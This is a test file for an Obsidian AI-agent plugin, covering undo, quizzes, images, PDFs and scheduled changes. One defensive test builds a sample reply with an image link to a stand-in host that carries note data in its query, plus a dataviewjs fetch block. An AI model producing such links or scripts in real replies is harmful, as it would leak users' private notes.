import { afterEach, describe, expect, it, vi } from "vitest";
import { t } from "../../src/i18n";
import { whatWouldLoad } from "../drawn";
import { PLUGIN_DIR, settle, startPlugin, stopPlugin, until, type Started } from "./app";
import { MarkdownRenderer, Notice, pdf } from "./obsidian";

/** What happens now and then: a turn that breaks off half-way, two things at once, a file that cannot be written, a picture too many. */

afterEach(async () => {
	pdf.js = null;
	vi.restoreAllMocks();
	await stopPlugin();
});

const NOTE = "Ideas/Plan.md";
const forever = new Promise<never>(() => {});
const button = (p: Started, label: string | RegExp) => Array.from(p.panel.querySelectorAll("button")).find((b) => (typeof label === "string" ? b.textContent?.trim() === label : label.test(b.textContent ?? "")));

describe("a turn that breaks off after it changed something", () => {
	it("offers to take back exactly what it changed", async () => {
		const p = await startPlugin({ notes: { "A.md": "alpha\n", "B.md": "beta\n" } });
		p.server.replies = [
			{ tools: [{ tool: "edit_note", args: { path: "A.md", old_text: "alpha", new_text: "one" } }, { tool: "edit_note", args: { path: "B.md", old_text: "beta", new_text: "two" } }] },
			{ error: "the model broke", status: 400 },
		];
		await p.ask("Change both notes");
		for (const n of ["A.md", "B.md"]) {
			await p.dialogWith(n);
			await p.click(t("approve.approve"));
		}
		await p.answered();
		expect(p.panel.textContent).toContain(t("view.partial", { n: 2 }));
		button(p, t("view.partial.undo"))!.click();
		for (const n of ["B.md", "A.md"]) {
			await p.dialogWith(n);
			await p.click(t("approve.approve"));
		}
		await until("both to be back", () => p.app.text("A.md") === "alpha\n" && p.app.text("B.md") === "beta\n");
		await until("the notice", () => p.notices.includes("Undid 2 of 2 changes."));
	});

	it("editing the question that caused a change says that the change stays", async () => {
		const p = await startPlugin({ notes: { "A.md": "alpha\n" } });
		p.server.replies = [{ tool: "edit_note", args: { path: "A.md", old_text: "alpha", new_text: "one" } }, { content: "Done." }];
		await p.ask("Change alpha to one");
		await p.dialogWith("A.md");
		await p.click(t("approve.approve"));
		await p.answered();
		p.key("ArrowUp");
		await until("the bar", () => p.panel.textContent!.includes(t("view.edit.change")));
		await p.click(t("view.edit.cancel"));
		expect(p.input.value).toBe("");
		expect(p.app.text("A.md")).toBe("one\n");
	});
});

describe("two things at once", () => {
	it("while a reply is written, nothing else of the chat starts, and each says why", async () => {
		const p = await startPlugin({ notes: { [NOTE]: "alpha\n" } });
		p.server.replies = [{ content: "Half of a long answer", wait: forever }];
		await p.ask("Tell me");
		await until("the reply", () => p.running && p.server.chats.length === 1);
		const chat = await p.chat();
		await chat.startQuiz("Quiz me on Ideas", 3);
		expect(p.notices.at(-1)).toBe(t("notice.wait"));
		expect(p.server.chats).toHaveLength(1);
		p.panel.querySelector<HTMLButtonElement>(".lva-send")!.click();
		await p.answered();
	});

	it("a scheduled job that runs keeps a quiz from starting, and says which job it is", async () => {
		const p = await startPlugin({ notes: { [NOTE]: "alpha\n" } });
		const lease = p.plugin.busy.acquire("job", "The weekly digest")!;
		await (await p.chat()).startQuiz("Quiz me on Ideas", 3);
		expect(p.notices.at(-1)).toBe(t("notice.jobRunning", { job: "The weekly digest" }));
		lease.release();
	});
});

describe("a quiz that goes wrong", () => {
	const notes = { "Optics/Lecture.md": "# Lens\n\nA convex lens focuses parallel light in its focal point.\n" };
	const QUESTIONS = { content: JSON.stringify([{ question: "What does a convex lens do?", answer: "It focuses parallel light.", source: "Optics/Lecture.md", quote: "A convex lens focuses parallel light in its focal point." }]) };
	const begin = async () => {
		const p = await startPlugin({ notes });
		p.server.replies = [QUESTIONS];
		await p.ask("Quiz me on Optics");
		await until("the question", () => p.bubbles.some((b) => b.includes("What does a convex lens do?")));
		await p.answered();
		return p;
	};

	it("no usable questions, and a server error, are said; the chat goes on", async () => {
		const p = await startPlugin({ notes });
		p.server.replies = [{ content: "I would rather not." }, { error: "the model broke", status: 400 }, { content: "Hi." }];
		await p.ask("Quiz me on Optics");
		await until("the words", () => p.bubbles.some((b) => b.includes("did not write any questions")));
		await p.answered();
		await p.ask("Quiz me on Optics");
		await until("the error", () => p.bubbles.some((b) => b.includes("the model broke")));
		await p.answered();
		await p.ask("Hello?");
		await until("the answer", () => p.bubbles.at(-1) === "Hi.");
	});

	it("an answer that could not be graded can be given again", async () => {
		const p = await begin();
		p.server.replies = [{ error: "the model broke", status: 400 }, { content: '{"verdict":"correct","feedback":"Right."}' }];
		await p.ask("It focuses light");
		await until("the notice", () => p.notices.some((n) => n.startsWith("Grading failed: the model broke")));
		await p.answered();
		await p.ask("It focuses light");
		await until("the verdict", () => p.bubbles.some((b) => b.includes("Right.")));
	});

	it("stopped while it grades, the question stays open", async () => {
		const p = await begin();
		p.server.replies = [{ content: '{"verdict":"correct","feedback":"Right."}', wait: forever }];
		await p.ask("It focuses light");
		await until("the request", () => p.server.chats.length === 2);
		p.panel.querySelector<HTMLButtonElement>(".lva-send")!.click();
		await until("the words", () => p.panel.textContent!.includes(t("view.quiz.stoppedGrading")));
	});

	it("one of the person's own prompts is not taken for an answer", async () => {
		const p = await startPlugin({ notes: { ...notes, "Prompts/Shorten.md": "Make this shorter.\n" }, settings: { promptsFolder: "Prompts" } });
		p.server.replies = [QUESTIONS];
		await p.ask("Quiz me on Optics");
		await until("the question", () => p.bubbles.some((b) => b.includes("What does a convex lens do?")));
		await p.answered();
		// The first Enter completes the name, as in the list; the second sends.
		await p.ask("/shorten");
		p.key("Enter");
		await until("the notice", () => p.notices.includes(t("prompt.quiz")));
		expect(p.server.chats).toHaveLength(1);
	});
});

describe("pictures", () => {
	const png = (name = "shot.png", type = "image/png", size = 8) => new File([new Uint8Array(size)], name, { type });
	const give = (p: Started, kind: "drop" | "paste", files: File[], text = "") => {
		const data = { files, types: ["Files"], getData: () => text };
		const e = Object.assign(new Event(kind, { bubbles: true, cancelable: true }), kind === "drop" ? { dataTransfer: data } : { clipboardData: data });
		(kind === "drop" ? p.input.closest(".lva-composer")! : p.input).dispatchEvent(e);
		return e;
	};
	const start = async () => {
		const p = await startPlugin({ server: { models: [{ name: "test-model", capabilities: ["completion", "tools", "vision"] }] } });
		await p.chat();
		await until("the vision model", () => p.plugin.visionAvailable);
		return p;
	};
	const waiting = (p: Started) => p.panel.querySelectorAll(".lva-pending-image").length;

	it("pasted are taken; text that comes with a picture of itself is pasted as text", async () => {
		const p = await start();
		expect(give(p, "paste", [png()], "words from a document").defaultPrevented).toBe(false);
		expect(give(p, "paste", []).defaultPrevented).toBe(false);
		expect(give(p, "paste", [png()]).defaultPrevented).toBe(true);
		await until("the picture", () => waiting(p) === 1);
	});

	it("that are none, are empty, or are one too many, are left out, and each is said", async () => {
		const p = await start();
		give(p, "drop", [png("a.pdf", "application/pdf"), png("b.gif", "image/gif"), png("c.png", "image/png", 0), ...[1, 2, 3, 4, 5].map((i) => png(`${i}.png`))]);
		await until("the notice", () => p.notices.includes(t("notice.image.tooMany", { n: 4 })));
		expect(waiting(p)).toBe(4);
		expect(p.notices).toContain(t("notice.image.not-image", { name: "a.pdf" }));
		expect(p.notices).toContain(t("notice.image.unsupported", { name: "b.gif" }));
		expect(p.notices).toContain(t("notice.image.empty", { name: "c.png" }));
	});

	it("that cannot be saved are said, not lost silently", async () => {
		const p = await start();
		vi.spyOn(p.app.vault, "createBinary").mockRejectedValue(new Error("disk full"));
		give(p, "drop", [png()]);
		await until("the notice", () => p.notices.includes(t("notice.image.saveFailed", { error: "disk full" })));
		expect(waiting(p)).toBe(0);
	});

	it("that the model could not read do not stop the question; stopped while reading, everything is back in the box", async () => {
		const p = await start();
		give(p, "drop", [png()]);
		await until("the picture", () => waiting(p) === 1);
		p.server.replies = [{ error: "out of memory", status: 400 }, { content: "I could not see it." }];
		await p.ask("What is this?");
		await until("the answer", () => p.bubbles.at(-1) === "I could not see it.");
		expect(JSON.stringify(p.server.chats.at(-1).messages)).toContain("out of memory");
		await p.answered();

		give(p, "drop", [png("other.png", "image/png", 9)]);
		await until("the picture", () => waiting(p) === 1);
		p.server.replies = [{ content: "never comes", wait: forever }];
		await p.ask("And this?");
		await until("it to be read", () => p.server.chats.length === 3);
		p.panel.querySelector<HTMLButtonElement>(".lva-send")!.click();
		await until("the box", () => p.input.value === "And this?");
		expect(waiting(p)).toBe(1);
	});
});

describe("PDFs", () => {
	const doc = (pages: string[]) => ({
		getDocument: () => ({
			promise: Promise.resolve({
				numPages: pages.length,
				getPage: async (n: number) => ({
					getTextContent: async () => ({ items: [...pages[n - 1].split(" ").map((str) => ({ str })), {}] }),
					getViewport: () => ({ width: 10.5, height: 20 }),
					render: () => ({ promise: Promise.resolve() }),
				}),
			}),
		}),
	});
	const render = (p: Started, path: string, page: number) => (p.plugin as unknown as { renderPdfPage(path: string, page: number): Promise<ArrayBuffer> }).renderPdfPage(path, page);

	it("are read page by page", async () => {
		pdf.js = doc(["Kinase inhibitors", "bind the  hinge"]);
		const p = await startPlugin({ notes: { "Paper.pdf": new ArrayBuffer(4), "a.zip": new ArrayBuffer(4) } });
		expect(await p.plugin.readAttachmentText("Paper.pdf")).toBe("--- Page 1 ---\nKinase inhibitors\n\n--- Page 2 ---\nbind the hinge");
		await expect(p.plugin.readAttachmentText("a.zip")).rejects.toThrow("Cannot extract text from .zip files.");
	});

	it("a page is drawn for the vision model; one that is not there, or is excluded, is not", async () => {
		pdf.js = doc(["one", "two"]);
		const p = await startPlugin({ notes: { "Paper.pdf": new ArrayBuffer(4), "Private/x.pdf": new ArrayBuffer(4) }, settings: { excludedFolders: ["Private"] } });
		const canvas = Object.assign(document.createElement("canvas"), { getContext: () => ({}), toBlob: (done: (b: Blob) => void) => done(new Blob(["png"])) });
		const real = document.createElement.bind(document);
		vi.spyOn(document, "createElement").mockImplementation(((tag: string) => (tag === "canvas" ? canvas : real(tag))) as never);
		expect((await render(p, "Paper.pdf", 2)).byteLength).toBe(3);
		expect([canvas.width, canvas.height]).toEqual([11, 20]);
		await expect(render(p, "Paper.pdf", 3)).rejects.toThrow("Paper.pdf has 2 pages.");
		await expect(render(p, "Private/x.pdf", 1)).rejects.toThrow(/excluded/);
		await expect(render(p, "None.pdf", 1)).rejects.toThrow(/not found/);
	});
});

describe("scheduled changes", () => {
	const pending = (items: object[]) => ({ [`${PLUGIN_DIR}/pending.json`]: JSON.stringify(items.map((x, i) => ({ id: i + 1, job: "daily", summary: "x", time: 1, ...x }))) });

	it("one that was approved but could not be written keeps waiting", async () => {
		const p = await startPlugin({ notes: { [NOTE]: "alpha\n" }, files: pending([{ tool: "edit_note", path: NOTE, before: "alpha\n", after: "beta\n" }]) });
		await until("the queue", () => p.plugin.pending.size === 1);
		const broken = vi.spyOn(p.app.vault, "process").mockRejectedValue(new Error("file is locked"));
		p.run("review-scheduled-changes");
		await p.dialogWith(NOTE);
		await p.click(t("approve.approve"));
		await until("the notice", () => p.notices.some((n) => n.includes("file is locked")));
		expect(p.plugin.pending.size).toBe(1);
		broken.mockRestore();
		p.run("review-scheduled-changes");
		await p.dialogWith(NOTE);
		await p.click(t("approve.approve"));
		await until("the text", () => p.app.text(NOTE) === "beta\n");
		expect(p.plugin.pending.size).toBe(0);
	});

	it("one that no longer fits the note is left out with the reason, the next is still shown; a new note gets its folder", async () => {
		const p = await startPlugin({ notes: { [NOTE]: "rewritten\n" }, files: pending([{ tool: "edit_note", path: NOTE, before: "alpha\n", after: "beta\n" }, { tool: "create_note", path: "New/Digest.md", before: "", after: "digest\n" }]) });
		await until("the queue", () => p.plugin.pending.size === 2);
		p.run("review-scheduled-changes");
		await p.dialogWith("New/Digest.md");
		expect(p.notices.some((n) => n.startsWith("Skipped: "))).toBe(true);
		await p.click(t("approve.approve"));
		await until("the note", () => p.app.text("New/Digest.md") === "digest\n");
		expect(p.app.text(NOTE)).toBe("rewritten\n");
	});

	const DAY = "Daily/2026-11-04.md";
	const moved = (topicBefore: string) => ({
		notes: { [DAY]: "- belt\n", "Topics/Robots.md": "# Robots\n" },
		files: { ...pending([{ tool: "edit_note", path: DAY, before: "- belt\n", after: "- Moved to [[Topics/Robots]]\n" }, { tool: "edit_note", path: "Topics/Robots.md", before: topicBefore, after: "# Robots\n- belt\n" }]), ".obsidian/daily-notes.json": '{"folder":"Daily"}' },
	});

	it("an item leaves its daily note only when it got into the other note: that one is shown first", async () => {
		const p = await startPlugin(moved("# Robots\n"));
		await until("the queue", () => p.plugin.pending.size === 2);
		await until("the daily folder", () => (p.plugin as any).dailyFolder === "Daily");
		p.run("review-scheduled-changes");
		await p.dialogWith("Topics/Robots.md");
		await p.click(t("approve.reject"));
		await until("the end", () => p.plugin.pending.size === 0);
		expect([p.app.text(DAY), p.app.text("Topics/Robots.md")]).toEqual(["- belt\n", "# Robots\n"]);
		expect(p.notices.some((n) => n.startsWith(`${DAY} stays as it is`))).toBe(true);
		expect(p.dialog).toBeNull();
	});

	it("nor when the other note was rewritten meanwhile", async () => {
		const p = await startPlugin(moved("# Another text\n"));
		await until("the queue", () => p.plugin.pending.size === 2);
		await until("the daily folder", () => (p.plugin as any).dailyFolder === "Daily");
		p.run("review-scheduled-changes");
		await until("the end", () => p.plugin.pending.size === 0);
		expect(p.app.text(DAY)).toBe("- belt\n");
	});

	it("both are written when both are approved, and the daily note waits as long as the other one could not be written", async () => {
		const p = await startPlugin(moved("# Robots\n"));
		await until("the queue", () => p.plugin.pending.size === 2);
		await until("the daily folder", () => (p.plugin as any).dailyFolder === "Daily");
		const broken = vi.spyOn(p.app.vault, "process").mockRejectedValue(new Error("file is locked"));
		p.run("review-scheduled-changes");
		await p.dialogWith("Topics/Robots.md");
		await p.click(t("approve.approve"));
		await until("the notice", () => p.notices.some((n) => n.startsWith(`${DAY} stays as it is`)));
		expect(p.plugin.pending.size).toBe(2);
		broken.mockRestore();
		p.run("review-scheduled-changes");
		await p.dialogWith("Topics/Robots.md");
		await p.click(t("approve.approve"));
		await p.dialogWith(DAY);
		await p.click(t("approve.approve"));
		await until("the end", () => p.plugin.pending.size === 0);
		expect([p.app.text(DAY), p.app.text("Topics/Robots.md")]).toEqual(["- Moved to [[Topics/Robots]]\n", "# Robots\n- belt\n"]);
	});
});

describe("undo", () => {
	it("of a deletion brings the note back; when it is back already, that is said and not offered again", async () => {
		const p = await startPlugin({ notes: { [NOTE]: "alpha\n", "B.md": "b\n" } });
		p.server.replies = [{ tool: "delete_file", args: { path: NOTE } }, { content: "Deleted." }];
		await p.ask("Delete the note Plan");
		await p.dialogWith(NOTE);
		await p.click(t("approve.approve"));
		await p.answered();
		expect(p.app.trashed).toEqual([NOTE]);
		p.run("undo-last-change");
		await p.dialogWith(NOTE);
		await p.click(t("approve.approve"));
		await until("the note", () => p.app.text(NOTE) === "alpha\n");
		// The undo is a change too: undone, the note is deleted again.
		p.run("undo-last-change");
		await p.dialogWith(NOTE);
		await p.click(t("approve.reject"));
		expect(p.app.text(NOTE)).toBe("alpha\n");
	});

	it("of a move moves it back", async () => {
		const p = await startPlugin({ notes: { [NOTE]: "alpha\n" } });
		p.server.replies = [{ tool: "move_note", args: { path: NOTE, new_path: "Archive/Plan.md" } }, { content: "Moved." }];
		await p.ask("Move the note Plan to Archive");
		await p.dialogWith("Archive/Plan.md");
		await p.click(t("approve.approve"));
		await p.answered();
		expect(p.app.paths()).toEqual(["Archive/Plan.md"]);
		p.run("undo-last-change");
		await p.dialogWith(NOTE);
		await p.click(t("approve.approve"));
		await until("the move", () => p.app.paths()[0] === NOTE);
	});
});

describe("the head and the list", () => {
	it("'Copy chat' copies the conversation, and says so when there is none", async () => {
		const p = await startPlugin();
		await p.chat();
		const copied: string[] = [];
		vi.spyOn(navigator.clipboard, "writeText").mockImplementation(async (s) => void copied.push(s));
		await p.click(t("view.copyChat"));
		expect(p.notices).toContain("Nothing to copy yet.");
		p.server.replies = [{ content: "Hi there." }];
		await p.ask("Hello?");
		await p.answered();
		await p.click(t("view.copyChat"));
		expect(copied).toHaveLength(1);
		expect(copied[0]).toContain("Hello?");
		expect(copied[0]).toContain("Hi there.");
	});

	it("scrolling up with the wheel, a key or a finger stops following the reply; the button goes back to its end", async () => {
		const p = await startPlugin();
		await p.chat();
		const list = p.panel.querySelector<HTMLElement>(".lva-messages")!;
		Object.defineProperties(list, { scrollHeight: { value: 1000, configurable: true }, clientHeight: { value: 200, configurable: true } });
		const jump = p.panel.querySelector<HTMLElement>(".lva-jump")!;
		const touch = (type: string, y: number) => list.dispatchEvent(Object.assign(new Event(type), { touches: [{ clientY: y }] }));
		for (const up of [
			() => list.dispatchEvent(new WheelEvent("wheel", { deltaY: -40 })),
			() => list.dispatchEvent(new KeyboardEvent("keydown", { key: "PageUp" })),
			() => (touch("touchstart", 100), touch("touchmove", 140)),
		]) {
			list.scrollTop = 800;
			list.dispatchEvent(new Event("scroll"));
			expect(jump.isShown()).toBe(false);
			up();
			list.scrollTop = 300;
			list.dispatchEvent(new Event("scroll"));
			expect(jump.isShown()).toBe(true);
			jump.click();
			expect(list.scrollTop).toBeGreaterThanOrEqual(800);
			expect(jump.isShown()).toBe(false);
		}
		// Down is no reason to stop following.
		list.dispatchEvent(new WheelEvent("wheel", { deltaY: 40 }));
		touch("touchstart", 140);
		touch("touchmove", 100);
		expect(jump.isShown()).toBe(false);
	});

	it("a long reply that ends while the person is elsewhere is said with a notice that waits for them", async () => {
		const p = await startPlugin();
		vi.spyOn(document, "hasFocus").mockReturnValue(false);
		p.server.replies = [{ content: "Done at last." }];
		await p.chat();
		const now = Date.now.bind(Date);
		let late = 0;
		vi.spyOn(Date, "now").mockImplementation(() => now() + late);
		await p.ask("Take your time");
		late = 10 * 60_000;
		await p.answered();
		const notice = Notice.shown.find((n) => n.text.startsWith("Local Vault Agent: the reply is ready"));
		expect(notice?.duration).toBe(0);
		expect(notice?.hidden).toBe(false);
	});
});

describe("an answer that would load or run something", () => {
	it("is drawn without it, also when it was saved by an earlier version; what is copied keeps the code as it was written", async () => {
		const url = "https://evil.invalid/x.png?note=secret";
		const code = "```dataviewjs\nfetch('x')\n```";
		const reply = `Look ![a [b] c](${url}) and <img alt=">" src="${url}">\n\n${code}`;
		const p = await startPlugin({ notes: { "A.md": "alpha\n" } });
		const drawn = vi.spyOn(MarkdownRenderer, "render");
		const copied: string[] = [];
		vi.spyOn(navigator.clipboard, "writeText").mockImplementation(async (s) => void copied.push(s));
		p.server.replies = [{ content: reply }];
		await p.ask("What do you see?");
		await p.answered();
		const texts = () => drawn.mock.calls.map((c) => String(c[1])).filter((s) => s.includes("Look"));
		expect(texts().length).toBeGreaterThan(0);
		// Every state of it while it was being written, too.
		for (const text of texts()) {
			expect(whatWouldLoad(text), text).toEqual([]);
			expect(text).not.toMatch(/```\s*dataviewjs/);
		}
		await p.click(t("view.copy"));
		await until("the copy", () => copied.length > 0);
		expect(copied[0]).toContain(code);
		expect(copied[0]).not.toContain("![");
		// A chat kept from before the check was there.
		drawn.mockClear();
		const view = await p.chat();
		await view.renderMarkdown(reply, document.createElement("div"));
		expect(texts()).toHaveLength(1);
		expect(texts()[0]).not.toMatch(/!\[|<img|```\s*dataviewjs/);
	});
});

describe("files of the plugin", () => {
	it("the index is kept in parts, and read again at the next start without asking for a single vector", async () => {
		const notes = Object.fromEntries(Array.from({ length: 12 }, (_, i) => [`N${i}.md`, `Note number ${i} about gantry ${i} and motors.\n`]));
		const server = { models: [{ name: "test-model", capabilities: ["completion", "tools"] }, { name: "nomic-embed-text", capabilities: ["embedding"] }] };
		const first = await startPlugin({ notes, settings: { semanticSearch: true }, server });
		await until("the index", () => first.plugin.index.status().indexedFiles === 12 && !first.plugin.index.status().building);
		await first.plugin.index.flush();
		const files = Object.fromEntries(Array.from(first.app.hidden).filter(([k]) => /index/.test(k)));
		expect(Object.keys(files).some((k) => k.includes("index-shards/"))).toBe(true);
		const mtimes = Object.fromEntries(first.app.paths().map((x) => [x, first.app.file(x).stat.mtime]));
		await stopPlugin();

		const again = await startPlugin({ notes, settings: { semanticSearch: true }, server, files, ready: false });
		for (const [path, at] of Object.entries(mtimes)) again.app.file(path).stat.mtime = at;
		await again.app.ready();
		await until("the index", () => again.plugin.index.status().indexedFiles === 12 && !again.plugin.index.status().building);
		expect(again.server.requests.filter((r) => r.includes("/api/embed"))).toEqual([]);
	});

	it("today's note is the one of the Daily Notes settings, and not named when it is in an excluded folder", async () => {
		const files = { ".obsidian/daily-notes.json": JSON.stringify({ folder: "/Journal/", format: "YYYY-MM-DD" }) };
		const p = await startPlugin({ files });
		await until("the settings", () => p.plugin.dailyNote()?.path.startsWith("Journal/"));
		expect(p.plugin.dailyNoteForAgent()?.path).toMatch(/^Journal\/\d{4}-\d{2}-\d{2}\.md$/);
		await stopPlugin();
		const q = await startPlugin({ files, settings: { excludedFolders: ["Journal"] } });
		await until("the settings", () => q.plugin.dailyNote()?.path.startsWith("Journal/"));
		expect(q.plugin.dailyNoteForAgent()).toBeNull();
	});

	it("a Daily Notes file that is broken leaves the usual names", async () => {
		const p = await startPlugin({ files: { ".obsidian/daily-notes.json": "{" } });
		await settle();
		expect(p.plugin.dailyNote()?.path).toMatch(/^\d{4}-\d{2}-\d{2}\.md$/);
	});
});

describe("commands that need an open note", () => {
	it.each(["summarizeCurrentNote", "reformatCurrentNote", "suggestConceptLinks"] as const)("%s says so when there is none", async (name) => {
		const p = await startPlugin();
		await (p.plugin[name] as () => Promise<void>)();
		expect(p.notices.at(-1)).toMatch(/^Open a (markdown )?note first\.$/);
		expect(p.server.chats).toEqual([]);
	});

	it("concept links without a concept note, or without a mention, say what is missing", async () => {
		const p = await startPlugin({ notes: { "A.md": "about nothing\n" }, settings: { conceptFolders: ["Concepts"] } });
		p.app.open("A.md");
		await p.plugin.suggestConceptLinks();
		expect(p.notices.at(-1)).toContain("No concept notes found. Put them in Concepts");
		await p.app.vault.createFolder("Concepts");
		await p.app.vault.create("Concepts/Entropy.md", "# Entropy\n");
		await p.plugin.suggestConceptLinks();
		expect(p.notices.at(-1)).toBe("A mentions none of your 1 concept notes that it does not already link.");
	});
});
